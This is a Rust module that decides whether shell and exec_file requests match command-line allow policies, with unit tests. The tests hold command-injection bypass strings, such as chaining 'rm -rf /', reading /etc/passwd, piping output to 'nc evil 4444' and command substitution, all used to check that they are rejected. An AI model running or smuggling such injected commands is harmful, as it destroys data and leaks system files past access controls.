//! Commandline policy matcher mirroring `@synapse/shared/access/policies/matchers.ts`.
//!
//! Implements exact, prefix, and tool matching for shell policies (`bash`,
//! `powershell`), `exec_file` policies (`argv_exact`, `argv_prefix`,
//! `argv_exact_preapproved`, `program_only`), and `sandbox` policies, with
//! full compound shell operator rejection and POSIX path normalization.

use serde::{Deserialize, Serialize};
use std::collections::HashSet;

const SANDBOX_MATCHER_MOUNT_POINTS: &[&str] =
    &["/conversation", "/actor", "/actor-conversation"];

const ARGV_EXACT_PREAPPROVED: &[(&str, &[&str])] = &[
    ("node", &["--version"]),
    ("node", &["-v"]),
    ("python", &["--version"]),
];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DevicePlatform {
    Win32,
    Linux,
    Darwin,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ShellExecutor {
    Bash,
    Powershell,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ShellMatchType {
    Exact,
    Prefix,
    Tool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ExecFileMatchType {
    ArgvExact,
    ArgvPrefix,
    ArgvExactPreapproved,
    ProgramOnly,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "executor", rename_all = "snake_case")]
pub enum CommandlinePolicy {
    #[serde(rename = "bash")]
    Bash {
        command_match_type: ShellMatchType,
        #[serde(default)]
        command_text: Option<String>,
        #[serde(default)]
        working_directory: Option<String>,
        #[serde(default)]
        allow_bundled_toolchain: Option<bool>,
        #[serde(default)]
        allowed_env: Option<Vec<String>>,
    },
    #[serde(rename = "powershell")]
    Powershell {
        command_match_type: ShellMatchType,
        #[serde(default)]
        command_text: Option<String>,
        #[serde(default)]
        working_directory: Option<String>,
        #[serde(default)]
        allow_bundled_toolchain: Option<bool>,
        #[serde(default)]
        allowed_env: Option<Vec<String>>,
    },
    #[serde(rename = "exec_file")]
    ExecFile {
        command_match_type: ExecFileMatchType,
        program: String,
        #[serde(default)]
        argv_prefix: Option<Vec<String>>,
        #[serde(default)]
        working_directory: Option<String>,
        #[serde(default)]
        allow_bundled_toolchain: Option<bool>,
        #[serde(default)]
        allowed_env: Option<Vec<String>>,
    },
    #[serde(rename = "sandbox")]
    Sandbox {
        #[serde(default)]
        working_directory: Option<String>,
        #[serde(default)]
        allowed_env: Option<Vec<String>>,
    },
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum CommandlineMatchRequest {
    Shell {
        executor: ShellExecutor,
        command: String,
        #[serde(default)]
        working_directory: Option<String>,
        #[serde(default)]
        platform: Option<DevicePlatform>,
    },
    ExecFile {
        program: String,
        argv: Vec<String>,
        #[serde(default)]
        working_directory: Option<String>,
        #[serde(default)]
        platform: Option<DevicePlatform>,
        #[serde(default)]
        requires_bundled: Option<bool>,
    },
}

/// Resolve and normalize a POSIX path. Handles leading slash, `..`, `.`,
/// doubled slashes, and trailing slashes. Returns `None` for empty inputs.
pub fn normalize_path_prefix(value: &str) -> Option<String> {
    let raw = value.trim();
    if raw.is_empty() {
        return None;
    }
    let is_absolute = raw.starts_with('/');
    let mut stack: Vec<&str> = Vec::new();
    for segment in raw.split('/').filter(|s| !s.is_empty() && *s != ".") {
        if segment == ".." {
            stack.pop();
            continue;
        }
        stack.push(segment);
    }
    let joined = stack.join("/");
    if is_absolute {
        Some(format!("/{joined}"))
    } else if joined.is_empty() {
        Some(".".to_string())
    } else {
        Some(joined)
    }
}

/// Returns `true` iff `target` equals `prefix` or is a child of `prefix/`.
pub fn path_within_prefix(target: &str, prefix: &str) -> bool {
    if target == prefix {
        return true;
    }
    if prefix.ends_with('/') {
        target.starts_with(prefix)
    } else {
        target.starts_with(&format!("{prefix}/"))
    }
}

/// Trim and reject empty command text.
pub fn normalize_command_text(value: Option<&str>) -> Option<&str> {
    let trimmed = value?.trim();
    if trimmed.is_empty() {
        None
    } else {
        Some(trimmed)
    }
}

/// Compound shell operators that break prefix/tool matching.
/// Matches `hasCompoundShellOperators` in `@synapse/shared/access/policies/matchers.ts`.
pub fn has_compound_shell_operators(command: &str) -> bool {
    command.contains("&&")
        || command.contains("||")
        || command.contains(';')
        || command.contains('|')
        || command.contains('\n')
        || command.contains('\r')
        || command.contains("$(")
        || command.contains('`')
        || command.contains("<(")
        || command.contains(">(")
        || command.contains('&')
        || command.contains('>')
        || command.contains('<')
}

/// Token-boundary aware prefix match: `git` does NOT match `git-credential`.
pub fn command_prefix_matches(prefix: &str, command: &str) -> bool {
    if command == prefix {
        return true;
    }
    let Some(rest) = command.strip_prefix(prefix) else {
        return false;
    };
    matches!(rest.chars().next(), Some(' ' | '\t' | '\n'))
}

/// Folds `python3 -> python`, `nodejs -> node`; other names pass through.
pub fn normalize_program_name(name: &str) -> &str {
    match name {
        "python3" => "python",
        "nodejs" => "node",
        other => other,
    }
}

/// Normalize a filesystem policy's path prefixes (deduplicated and sorted).
pub fn normalize_path_prefixes(prefixes: &[String]) -> Vec<String> {
    let set: HashSet<String> = prefixes
        .iter()
        .filter_map(|p| normalize_path_prefix(p))
        .collect();
    let mut out: Vec<String> = set.into_iter().collect();
    out.sort();
    out
}

fn working_dir_check_passes(policy_dir: Option<&str>, call_dir: Option<&str>) -> bool {
    let Some(p_dir) = policy_dir else {
        return true;
    };
    let Some(norm_policy_dir) = normalize_path_prefix(p_dir) else {
        return false;
    };
    let Some(c_dir) = call_dir else {
        return false;
    };
    let Some(norm_call_dir) = normalize_path_prefix(c_dir) else {
        return false;
    };
    path_within_prefix(&norm_call_dir, &norm_policy_dir)
}

fn sandbox_policy_allows<'a>(
    policy: &'a CommandlinePolicy,
    policy_working_dir: Option<&str>,
    request: &CommandlineMatchRequest,
) -> Option<&'a CommandlinePolicy> {
    let (platform, call_dir_raw) = match request {
        CommandlineMatchRequest::Shell {
            platform,
            working_directory,
            ..
        } => (*platform, working_directory.as_deref()),
        CommandlineMatchRequest::ExecFile {
            platform,
            working_directory,
            ..
        } => (*platform, working_directory.as_deref()),
    };

    if platform == Some(DevicePlatform::Win32) {
        return None;
    }

    let call_dir = normalize_path_prefix(call_dir_raw?)?;
    let within_a_mount = SANDBOX_MATCHER_MOUNT_POINTS
        .iter()
        .any(|mount| path_within_prefix(&call_dir, mount));
    if !within_a_mount {
        return None;
    }

    if let Some(cap_raw) = policy_working_dir {
        let cap = normalize_path_prefix(cap_raw)?;
        if !path_within_prefix(&call_dir, &cap) {
            return None;
        }
    }

    Some(policy)
}

/// Authoritative commandline authorization decision.
/// Returns `Some(policy)` on match or `None` on denial.
pub fn commandline_policy_allows<'a>(
    policy: &'a CommandlinePolicy,
    request: &CommandlineMatchRequest,
) -> Option<&'a CommandlinePolicy> {
    if let CommandlinePolicy::Sandbox {
        working_directory, ..
    } = policy
    {
        return sandbox_policy_allows(policy, working_directory.as_deref(), request);
    }

    match (policy, request) {
        (
            CommandlinePolicy::Bash {
                command_match_type,
                command_text,
                working_directory: policy_wd,
                ..
            },
            CommandlineMatchRequest::Shell {
                executor: ShellExecutor::Bash,
                command,
                working_directory: req_wd,
                platform,
            },
        )
        | (
            CommandlinePolicy::Powershell {
                command_match_type,
                command_text,
                working_directory: policy_wd,
                ..
            },
            CommandlineMatchRequest::Shell {
                executor: ShellExecutor::Powershell,
                command,
                working_directory: req_wd,
                platform,
            },
        ) => {
            if *platform == Some(DevicePlatform::Win32)
                && (policy_wd.is_some() || req_wd.is_some())
            {
                return None;
            }
            if matches!(policy, CommandlinePolicy::Powershell { .. })
                && *command_match_type != ShellMatchType::Exact
            {
                return None;
            }
            if !working_dir_check_passes(policy_wd.as_deref(), req_wd.as_deref()) {
                return None;
            }
            let norm_cmd = normalize_command_text(Some(command))?;
            let granted_text = normalize_command_text(command_text.as_deref())?;
            match command_match_type {
                ShellMatchType::Exact => {
                    if granted_text == norm_cmd {
                        Some(policy)
                    } else {
                        None
                    }
                }
                ShellMatchType::Prefix => {
                    if has_compound_shell_operators(norm_cmd) {
                        return None;
                    }
                    if command_prefix_matches(granted_text, norm_cmd) {
                        Some(policy)
                    } else {
                        None
                    }
                }
                ShellMatchType::Tool => {
                    if has_compound_shell_operators(norm_cmd) {
                        return None;
                    }
                    let head = norm_cmd.split_whitespace().next().unwrap_or("");
                    if head == granted_text {
                        Some(policy)
                    } else {
                        None
                    }
                }
            }
        }
        (
            CommandlinePolicy::ExecFile {
                command_match_type,
                program: policy_program,
                argv_prefix,
                working_directory: policy_wd,
                allow_bundled_toolchain,
                ..
            },
            CommandlineMatchRequest::ExecFile {
                program: req_program,
                argv,
                working_directory: req_wd,
                platform,
                requires_bundled,
            },
        ) => {
            if *platform == Some(DevicePlatform::Win32)
                && (policy_wd.is_some() || req_wd.is_some())
            {
                return None;
            }
            if !working_dir_check_passes(policy_wd.as_deref(), req_wd.as_deref()) {
                return None;
            }
            if *requires_bundled == Some(true) && *allow_bundled_toolchain != Some(true) {
                return None;
            }
            let norm_policy_prog = normalize_program_name(policy_program);
            let norm_req_prog = normalize_program_name(req_program);

            if *command_match_type == ExecFileMatchType::ArgvExactPreapproved {
                for (entry_prog, entry_argv) in ARGV_EXACT_PREAPPROVED {
                    if normalize_program_name(entry_prog) == norm_req_prog
                        && argv.len() == entry_argv.len()
                        && argv.iter().zip(entry_argv.iter()).all(|(a, b)| a == b)
                    {
                        return Some(policy);
                    }
                }
                return None;
            }

            if norm_policy_prog != norm_req_prog {
                return None;
            }

            match command_match_type {
                ExecFileMatchType::ArgvExact => {
                    let prefix = argv_prefix.as_ref()?;
                    if argv == prefix {
                        Some(policy)
                    } else {
                        None
                    }
                }
                ExecFileMatchType::ArgvPrefix => {
                    let prefix = argv_prefix.as_ref()?;
                    if prefix.is_empty() || prefix.len() > argv.len() {
                        return None;
                    }
                    if argv[..prefix.len()] == prefix[..] {
                        Some(policy)
                    } else {
                        None
                    }
                }
                ExecFileMatchType::ProgramOnly => Some(policy),
                ExecFileMatchType::ArgvExactPreapproved => unreachable!(),
            }
        }
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn bash_policy(
        match_type: ShellMatchType,
        text: &str,
        wd: Option<&str>,
    ) -> CommandlinePolicy {
        CommandlinePolicy::Bash {
            command_match_type: match_type,
            command_text: Some(text.to_string()),
            working_directory: wd.map(str::to_string),
            allow_bundled_toolchain: None,
            allowed_env: None,
        }
    }

    fn bash_req(cmd: &str, wd: Option<&str>) -> CommandlineMatchRequest {
        CommandlineMatchRequest::Shell {
            executor: ShellExecutor::Bash,
            command: cmd.to_string(),
            working_directory: wd.map(str::to_string),
            platform: Some(DevicePlatform::Linux),
        }
    }

    #[test]
    fn exact_match_allows_identical_and_trimmed() {
        let p = bash_policy(ShellMatchType::Exact, "git status", None);
        assert!(commandline_policy_allows(&p, &bash_req("git status", None)).is_some());
        assert!(commandline_policy_allows(&p, &bash_req("  git status  ", None)).is_some());
        assert!(commandline_policy_allows(&p, &bash_req("git status -s", None)).is_none());
    }

    #[test]
    fn prefix_match_enforces_token_boundary() {
        let p = bash_policy(ShellMatchType::Prefix, "git", None);
        assert!(commandline_policy_allows(&p, &bash_req("git", None)).is_some());
        assert!(commandline_policy_allows(&p, &bash_req("git status", None)).is_some());
        assert!(commandline_policy_allows(&p, &bash_req("git\tlog", None)).is_some());
        // Must NOT match git-credential
        assert!(commandline_policy_allows(&p, &bash_req("git-credential", None)).is_none());
    }

    #[test]
    fn tool_match_checks_head_token() {
        let p = bash_policy(ShellMatchType::Tool, "ls", None);
        assert!(commandline_policy_allows(&p, &bash_req("ls", None)).is_some());
        assert!(commandline_policy_allows(&p, &bash_req("ls -la /tmp", None)).is_some());
        assert!(commandline_policy_allows(&p, &bash_req("lsof", None)).is_none());
    }

    #[test]
    fn compound_operators_rejected_in_prefix_and_tool_modes() {
        let bypasses = [
            "git status && rm -rf /",
            "git status || cat /etc/passwd",
            "git status; id",
            "git status | nc evil 4444",
            "git status\nid",
            "git status\rid",
            "git status $(whoami)",
            "git status `whoami`",
            "git diff <(cat /etc/passwd)",
            "git status >(cat)",
            "git status &",
            "git status > /tmp/out",
            "git status < /etc/passwd",
        ];
        for match_type in [ShellMatchType::Prefix, ShellMatchType::Tool] {
            let p = bash_policy(match_type, "git", None);
            for payload in bypasses {
                assert!(
                    commandline_policy_allows(&p, &bash_req(payload, None)).is_none(),
                    "compound operator bypass should be rejected for {match_type:?}: {payload:?}"
                );
            }
        }
    }

    #[test]
    fn working_directory_fencing_blocks_traversal() {
        let p = bash_policy(ShellMatchType::Prefix, "ls", Some("/workspace/repo"));
        assert!(commandline_policy_allows(&p, &bash_req("ls", Some("/workspace/repo"))).is_some());
        assert!(
            commandline_policy_allows(&p, &bash_req("ls", Some("/workspace/repo/src"))).is_some()
        );
        assert!(commandline_policy_allows(
            &p,
            &bash_req("ls", Some("/workspace/repo/../secret"))
        )
        .is_none());
        assert!(commandline_policy_allows(&p, &bash_req("ls", None)).is_none());
    }

    #[test]
    fn powershell_only_supports_exact() {
        let p = CommandlinePolicy::Powershell {
            command_match_type: ShellMatchType::Prefix,
            command_text: Some("Get-ChildItem".into()),
            working_directory: None,
            allow_bundled_toolchain: None,
            allowed_env: None,
        };
        let req = CommandlineMatchRequest::Shell {
            executor: ShellExecutor::Powershell,
            command: "Get-ChildItem C:\\".into(),
            working_directory: None,
            platform: Some(DevicePlatform::Win32),
        };
        assert!(commandline_policy_allows(&p, &req).is_none());
    }

    #[test]
    fn exec_file_aliases_and_bundled_gate() {
        let p = CommandlinePolicy::ExecFile {
            command_match_type: ExecFileMatchType::ArgvPrefix,
            program: "python".into(),
            argv_prefix: Some(vec!["-m".into(), "pytest".into()]),
            working_directory: None,
            allow_bundled_toolchain: Some(false),
            allowed_env: None,
        };
        let req = CommandlineMatchRequest::ExecFile {
            program: "python3".into(),
            argv: vec!["-m".into(), "pytest".into(), "-q".into()],
            working_directory: None,
            platform: Some(DevicePlatform::Linux),
            requires_bundled: Some(false),
        };
        assert!(commandline_policy_allows(&p, &req).is_some());

        let req_bundled = CommandlineMatchRequest::ExecFile {
            program: "python3".into(),
            argv: vec!["-m".into(), "pytest".into()],
            working_directory: None,
            platform: Some(DevicePlatform::Linux),
            requires_bundled: Some(true),
        };
        assert!(commandline_policy_allows(&p, &req_bundled).is_none());
    }

    #[test]
    fn sandbox_requires_mount_point_and_rejects_win32() {
        let p = CommandlinePolicy::Sandbox {
            working_directory: Some("/conversation/sub".into()),
            allowed_env: None,
        };
        assert!(commandline_policy_allows(&p, &bash_req("rm -rf /", Some("/conversation/sub/a"))).is_some());
        assert!(commandline_policy_allows(&p, &bash_req("ls", Some("/conversation"))).is_none());
        assert!(commandline_policy_allows(&p, &bash_req("ls", Some("/etc"))).is_none());

        let win_req = CommandlineMatchRequest::Shell {
            executor: ShellExecutor::Bash,
            command: "ls".into(),
            working_directory: Some("/conversation/sub".into()),
            platform: Some(DevicePlatform::Win32),
        };
        assert!(commandline_policy_allows(&p, &win_req).is_none());
    }
}
